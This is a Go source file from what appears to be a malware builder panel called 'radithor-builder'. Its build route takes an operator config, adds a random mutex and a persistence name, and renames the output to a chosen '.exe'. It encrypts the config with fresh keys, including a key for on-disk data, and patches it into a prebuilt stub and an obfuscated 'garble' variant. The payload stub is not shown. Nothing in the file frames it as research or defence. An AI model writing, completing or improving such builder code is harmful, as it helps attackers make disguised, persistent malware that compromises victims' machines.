package routes

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"os"
	"strings"
	"time"

	"shared"
	"shared/config"

	"radithor-builder/store"
	"radithor-builder/utils"

	"github.com/horobimasu/gotils"
)

var ignroedConfigs = []string{
	"end_to_end_encryption",
	"save_config",
	"obfuscate_site_title",
	"tag",
}

func generateBuild(w http.ResponseWriter, r *http.Request) {
	utils.NewLogChunk()

	store.BuildId = time.Now().UnixNano()
	store.BuildTag = ""

	radithorStubPath := utils.GetSameDirFilePath("radithor.bin")
	if radithorStubPath == "" {
		http.Error(w, "failed to find radithor stub", http.StatusInternalServerError)
		return
	}

	radithorConfigMapPath := utils.GetSameDirFilePath("radithor.cfgmap.json")
	if radithorConfigMapPath == "" {
		http.Error(w, "failed to find radithor config map", http.StatusInternalServerError)
		return
	}

	var rawBody map[string]any

	err := json.NewDecoder(r.Body).Decode(&rawBody)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to decode body - %v", err), http.StatusInternalServerError)
		return
	}

	decryptedBody := make(map[string]json.RawMessage)

	if store.SharedSecret != nil {
		hashedSharedSecret := sha256.Sum256(store.SharedSecret)

		for name, encodedData := range rawBody {
			data, _ := encodedData.(string)

			decodedData, err := base64.StdEncoding.DecodeString(data)
			if err != nil {
				http.Error(w, fmt.Sprintf("failed to decode %q - %v", name, err), http.StatusBadRequest)
				return
			}

			decrypted, err := gotils.DecryptAesGcm(decodedData, hashedSharedSecret[:])
			if err != nil {
				http.Error(w, fmt.Sprintf("failed to decrypt %q - %v", name, err), http.StatusBadRequest)
				return
			}

			decryptedBody[name] = json.RawMessage(decrypted)
		}
	} else {
		for k, v := range rawBody {
			value, err := json.Marshal(v)
			if err != nil {
				http.Error(w, fmt.Sprintf("failed to marshal %s - %v", k, err), http.StatusBadRequest)
				return
			}

			decryptedBody[k] = value
		}
	}

	marshalledBody, err := json.Marshal(decryptedBody)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to encode body - %v", err), http.StatusBadRequest)
		return
	}

	var reqBody map[string]any

	err = json.Unmarshal(marshalledBody, &reqBody)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to decode body - %v", err), http.StatusBadRequest)
		return
	}

	configIdData, err := os.ReadFile(radithorConfigMapPath)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to read radithor config map - %v", err), http.StatusBadRequest)
		return
	}

	store.BuildTag, _ = reqBody["tag"].(string)

	reqBody["mutex_name"] = gotils.GenRandomString(14, gotils.CHARSET_ALPHABETIC)

	useCustomName, _ := reqBody["use_custom_name"].(bool)
	customName := fmt.Sprint(reqBody["custom_name"])
	persistenceName := fmt.Sprint(reqBody["persistence_name"])

	if useCustomName && !strings.HasSuffix(customName, ".exe") {
		reqBody["custom_name"] = fmt.Sprintf("%s.exe", customName)

		utils.LogWarning(
			"added .exe suffix to custom name (%s -> %s)",
			customName,
			reqBody["custom_name"],
		)
	}

	if len(persistenceName) == 0 {
		reqBody["persistence_name"] = gotils.GenRandomString(6, gotils.CHARSET_ALPHABETIC)

		utils.LogWarning(
			"randomized persistence name to %q as it cannot be empty",
			reqBody["persistence_name"],
		)
	}

	var rawConfigIds map[string]uint

	err = json.Unmarshal(configIdData, &rawConfigIds)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to decode radithor config map - %v", err), http.StatusBadRequest)
		return
	}

	configIds := make(map[string]uint8, len(rawConfigIds))
	for name, id := range rawConfigIds {
		configIds[name] = uint8(id)
	}

	encoded, err := config.EncodeConfigs(reqBody, configIds, ignroedConfigs, utils.LogDebug)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to encode radithor config - %v", err), http.StatusBadRequest)
		return
	}

	configEncryptionKey, err := gotils.GenRandomBytes(shared.ENCRYPTION_KEY_LEN)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to generate encryption key for config - %v", err), http.StatusBadRequest)
		return
	}

	diskFileDataEncryptionKey, err := gotils.GenRandomBytes(shared.ENCRYPTION_KEY_LEN)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to generate encryption key for radithor disk files - %v", err), http.StatusBadRequest)
		return
	}

	encryptedConfig, err := gotils.EncryptAesGcm(encoded, configEncryptionKey)
	if err != nil {
		http.Error(w, fmt.Sprintf("failed to encrypt config - %v", err), http.StatusBadRequest)
		return
	}

	encryptionKeys := make([]byte, 0, shared.RADITHOR_ENCRYPTION_KEYS_LEN)
	encryptionKeys = append(encryptionKeys, configEncryptionKey...)
	encryptionKeys = append(encryptionKeys, diskFileDataEncryptionKey...)

	if !store.DONT_LOG_BUILD_INFO {
		utils.LogInfo("config encryption key: %x", configEncryptionKey)
		utils.LogInfo("disk file data key: %x", diskFileDataEncryptionKey)
		utils.LogInfo("encrypted config hash: %x", sha256.Sum256(encryptedConfig))
	}

	err = utils.FinalizeBuild("radithor.exe", radithorStubPath, encryptedConfig, encryptionKeys)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}

	garbledRadithorStubPath := utils.GetSameDirFilePath("radithor.garble.bin")
	if garbledRadithorStubPath == "" {
		w.WriteHeader(http.StatusOK)
		return
	}

	err = utils.FinalizeBuild("radithor.garble.exe", garbledRadithorStubPath, encryptedConfig, encryptionKeys)
	if err != nil {
		http.Error(w, err.Error(), http.StatusInternalServerError)
		return
	}

	w.WriteHeader(http.StatusOK)
}
